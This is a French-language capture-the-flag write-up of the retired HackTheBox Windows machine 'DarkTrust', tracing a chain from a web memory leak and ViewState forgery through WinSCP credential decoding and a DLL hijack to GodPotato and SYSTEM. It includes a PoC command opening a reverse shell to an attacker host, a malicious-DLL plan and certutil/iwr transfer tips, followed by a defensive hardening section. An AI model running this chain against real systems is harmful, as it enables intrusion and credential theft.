# DarkTrust — HTB (retired, Medium, Windows)

> Machine **retirée**. Notes d'apprentissage en français. 1re machine **medium** (après un tier easy complet) et 1re box du **pivot Windows**.
> Condition : **à l'aveugle d'abord**, write-up officiel gardé seulement pour des hints sur blocage extrême (et un coup de pouce assumé en fin de privesc).
> **Flags retirés.** Clé machine **tronquée**, IP en placeholders (`<IP>` = cible, `<KALI>` = attaquant).

DarkTrust = **Windows Server 2025 Datacenter standalone** (WORKGROUP) sous IIS 10. La chaîne enchaîne trois CVE récentes : un foothold web pré-auth, un credential réutilisé, puis une élévation locale par CVE. C'est l'illustration parfaite de la différence easy → medium : une **chaîne** de pivots, pas une faille isolée.

**Chaîne :** iis2bleed (fuite machineKey → RCE) → `svc_web` → creds WinSCP → RDP `sarah` → TrustFall (copie fichier en SYSTEM) → DLL hijack → `NETWORK SERVICE` + SeImpersonate → GodPotato → SYSTEM.

---

## 1. Recon

- `nmap` → **443** (IIS 10, ASP.NET WebForms, `X-AspNet-Version: 4.0.30319`, HTTP/2 via ALPN) + **3389** RDP. Hostname `DARKTRUST`.
- Site statique « DarkTrust Advisory ». Champs cachés `__VIEWSTATE` + `__VIEWSTATEGENERATOR = CA0B0334`.
- `shortscan` → **`WEB~1.CON`** = nom court NTFS 8.3 de `web.config` (le filtrage IIS bloque `web.config`/`.config` par nom/extension, **pas** le nom court 8.3).
- Murs : `machineKey` pas une clé par défaut, `web.config` non servable directement, `trace.axd` localOnly.

## 2. Foothold — iis2bleed (CVE-2026-145705)

Sur-lecture mémoire (famille Heartbleed) dans `http.sys` : sur le chemin **HTTP/2 + cache-miss** (`?r=<random>`), un **compteur de ranges périmé** fait lire au-delà du tampon fichier dans le tas voisin. En plaçant `web.config` (via le nom 8.3 `WEB~1.CON`) à côté d'un **véhicule** (`index.html`, ≥ 4096 octets) dans le cache, on **saigne le `machineKey`**.

Clé fuitée (tronquée) : `validationKey = C7B7A4D0…B2C3`, `validation = SHA1`, `targetFramework = 4.0`.

Avec la clé + `targetFramework=4.0` (MAC legacy `HMACSHA1(key, payload || generator)`) + le `__VIEWSTATEGENERATOR`, on forge un **ViewState** `TypeConfuseDelegate` signé → la désérialisation exécute la commande avant toute logique de page (réponse 500 **après** exécution).

> 🧠 **Leçon-mère.** J'ai perdu deux soirs à forger le ViewState **à la main** (ysoserial.net) : silence total, impossible de trancher entre MAC rejeté et égress bloqué. La bascule gagnante = **le PoC iis2bleed en mode full-chain**, en lui **donnant la clé déjà fuitée** :
> `python3 iis2bleed.py <IP> --validation-key <clé> --alg SHA1 --lhost <KALI> --lport 4444`
> Sur HTB le **machineKey est gravé dans l'image → survit au reset** : une clé fuitée reste valide le lendemain sur une nouvelle IP. Le flag `--validation-key` (« skip leak ») existe pile pour ça. **Lire le `-h` d'un outil vaut mieux que s'acharner.**

→ shell **`darktrust\svc_web`** → `user.txt`.

## 3. Mouvement latéral — WinSCP → sarah

- `C:\Program Files\WinSCP\WinSCP.ini` (config **globale**, lisible par `svc_web`) → session `sarah@dc.darktrust.htb` avec un `Password=` **obfusqué réversible** (`UseMasterPassword=0`).
- Décodage **local** : l'obfuscation WinSCP utilise `host + user` comme clé → petit script Python (`winscppasswd` / équivalent). (On ne poste jamais un cred sur un décodeur en ligne.)
- ⚠️ **Fausse piste** : `HostName=dc.darktrust.htb` laisse croire à un Active Directory. SConfig affiche `Workgroup: WORKGROUP` → la machine est **standalone** ; `dc.darktrust.htb` n'était que la cible SFTP distante de sarah.
- `evil-winrm` échoue (5985 **filtré** en externe ; seuls 443+3389 exposés) → **RDP** (`xfreerdp /u:sarah …`) → session restreinte **SConfig** (kiosque) → **option 15** = sortie PowerShell. `sarah` = `Users` + `Remote Desktop Users`, **aucun privilège**.

## 4. Élévation de privilèges — TrustFall → DLL hijack → SeImpersonate → SYSTEM

Beaucoup d'impasses (web.config, `inetpub\history`, un `setup.ps1` **leurre**, tâches planifiées, DACL de services via `accesschk`, cmdkey, historique PowerShell, autologon, `Windows.old`, réutilisation Admin, PuTTY…). La bonne porte n'était **ni une misconfig ni un credential**, mais une **CVE locale contre le build exact** (Server 2025, **build 26100**).

1. **Repérage** : `tasklist` montre des `cmd`/`powershell` en **Session 0** avec propriétaire illisible → signe d'une **automatisation privilégiée** (un « pspy du pauvre » = boucle WMI `Win32_Process`).
2. **TrustFall (CVE-2026-88235)** : la classe COM **CBS Session** tourne en LocalSystem et accepte tout appelant portant le SID **INTERACTIVE** (fourni par RDP). `CreateExternalTransformerExecutor` + manifeste `CopyData` → **copie d'un fichier arbitraire en tant que SYSTEM**. PoC compilé en cross-compilation : `x86_64-w64-mingw32-gcc -municode -lole32 -luuid`.
   > ⚠️ TrustFall **ne fait que copier** — aucune exécution par lui-même.
3. **DLL hijack** : `systeminfo` charge `tzres.dll` depuis `C:\Windows\System32\wbem\`. On y **copie (via TrustFall) une `tzres.dll` malveillante** (reverse shell msfvenom) → `systeminfo` → shell **`NT AUTHORITY\NETWORK SERVICE`**. (Le `ERROR: The remote procedure call failed` de `systeminfo` = signature normale que la DLL a pris la main.)
4. **Le pivot clé** : ce compte n'est pas SYSTEM, mais il possède **`SeImpersonatePrivilege`** (celui qui manquait à `svc_web`/`sarah`).
5. **GodPotato** (build .NET 4) abuse de `SeImpersonate` (vol de token via DCOM/RPC) → **`NT AUTHORITY\SYSTEM`** → `root.txt`.

La box boucle élégamment : on traquait `SeImpersonate` dès le départ, TrustFall est le pont qui y mène.

## 5. Leçons

1. **« Inscriptible » ≠ privesc.** Un emplacement modifiable ne sert que s'il existe un **exécuteur privilégié** qui le lit (`setup.ps1` et le `WindowsApps` du profil = inscriptibles mais sans exécuteur = inutiles).
2. **Prouver avant d'enterrer une piste.** `setup.ps1` n'a été écarté qu'après avoir vérifié : aucune tâche, aucun service, aucune référence disque, jamais modifié.
3. **Une famille de privesc à part entière = la CVE locale contre le build de l'OS**, distincte des misconfigs/credentials. Savoir chercher une CVE par version/build est la compétence du tier medium+.
4. Un **utilisateur sans privilège** reste dangereux via son **SID INTERACTIVE** (RDP) + un composant COM SYSTEM vulnérable.
5. **Chaîne de privesc à deux étages** : copie-fichier SYSTEM → DLL hijack → `NETWORK SERVICE` → `SeImpersonate` → GodPotato → SYSTEM.
6. **Cross-compiler du Windows depuis Kali** = `x86_64-w64-mingw32-gcc` (le `gcc` natif ne connaît pas `windows.h`).
7. **Transfert sans égress** : lecteur RDP (`\\tsclient\`) ou `certutil`/`iwr` en HTTP. Attention : `cmd` ≠ PowerShell (`dir`/`certutil` vs `ls`/`iwr`).

## 6. Défense (réflexe purple-team)

- **iis2bleed** : appliquer le correctif cumulatif ; côté durcissement, désactiver les **noms courts 8.3** (`fsutil 8dot3name set 1` + suppression des noms existants), **chiffrer les sections** de `web.config` (`aspnet_regiis -pe`), et **faire tourner la `machineKey`** (toute fuite doit être considérée comme compromission permanente tant qu'elle n'est pas changée).
- **ViewState** : garder `enableViewStateMac` + **chiffrement** ViewState et définir un **`ViewStateUserKey`** (lie le ViewState à la session → une clé seule ne suffit plus à forger).
- **Credentials WinSCP** : ne **jamais** stocker un mot de passe sans master password ; proscrire les `WinSCP.ini` globaux contenant des creds ; comptes de service au moindre privilège.
- **TrustFall** : correctif de décembre ; restreindre qui obtient le SID **INTERACTIVE** (accès RDP) ; surveiller les activations anormales de la classe COM CBS Session.
- **DLL hijack `System32\wbem\tzres.dll`** : la cause racine est la **primitive de copie en SYSTEM** ; durcir les ACL, activer **WDAC/AppLocker** et la protection anti-tamper, journaliser la création de DLL dans les dossiers système.
- **SeImpersonate / potatoes** : minimiser `SeImpersonate` sur les comptes de service ; mais ici la vraie parade est en amont (empêcher le passage à `NETWORK SERVICE`).

---

*Notes d'apprentissage — test autorisé uniquement (HackTheBox).*
